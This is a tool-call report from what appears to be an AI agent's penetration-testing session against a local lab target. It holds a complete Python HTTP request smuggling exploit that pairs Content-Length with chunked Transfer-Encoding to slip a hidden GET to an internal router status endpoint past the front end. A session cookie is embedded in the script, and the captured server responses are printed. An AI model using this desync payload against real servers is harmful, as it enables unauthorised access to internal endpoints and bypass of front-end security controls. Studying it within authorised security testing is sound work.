# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MrKp0QlsDqLCu8PUU4sJdDXpsq
- **Identifier**: smuggle_chipset_status

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 - <<'EOF'
    import socket, time, re
    COOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'
    def smug_capture(inner):
        body=('0\r\n\r\n'+inner).encode()
        data=(f'POST / HTTP/1.1\r\nHost: 127.0.0.1:32862\r\nCookie: session={COOKIE}\r\nContent-Length: {len(body)}\r\nTransfer-Encoding: chunked\r\n\r\n').encode()+body
        s=socket.create_connection(('127.0.0.1',32862),timeout=5)
        s.sendall(data); time.sleep(0.6)
        s.sendall(b'GET / HTTP/1.1\r\nHost: 127.0.0.1:32862\r\n\r\n')
        s.settimeout(5); buf=b''
        try:
            while True:
                c=s.recv(4096)
                if not c: break
                buf+=c
        except socket.timeout: pass
        s.close(); return buf
    inner='GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n'
    b=smug_capture(inner)
    starts=[m.start() for m in re.finditer(rb'HTTP/1\.1 \d{3}', b)]
    for j,st in enumerate(starts):
        e=starts[j+1] if j+1<len(starts) else len(b)
        c=b[st:e]
        clm=re.search(rb'Content-Length: (\d+)',c[:400])
        print('resp',j+1,c[:15],clm.group(1) if clm else b'?')
        if j==1:
            print(c[:900].decode(errors='replace'))
    open('/tmp/hrs_chip_status.bin','wb').write(b)
    EOF
runtime_id: 8e726961-be6c-4e6c-936d-dd85613c8bf6
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 5667,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
resp 1 b'HTTP/1.1 405 ME' b'153'
resp 2 b'HTTP/1.1 404 NO' b'207'
HTTP/1.1 404 NOT FOUND
Date: Tue, 01 Dec 2026 05:37:08 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 207
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>

resp 3 b'HTTP/1.1 302 FO' b'199'

[info] Process observation complete in 5667ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/74_bash_smuggle_chipset_status/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/74_bash_smuggle_chipset_status/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/74_bash_smuggle_chipset_status/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/74_bash_smuggle_chipset_status/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/74_bash_smuggle_chipset_status/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/74_bash_smuggle_chipset_status/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/74_bash_smuggle_chipset_status/manifest.json)
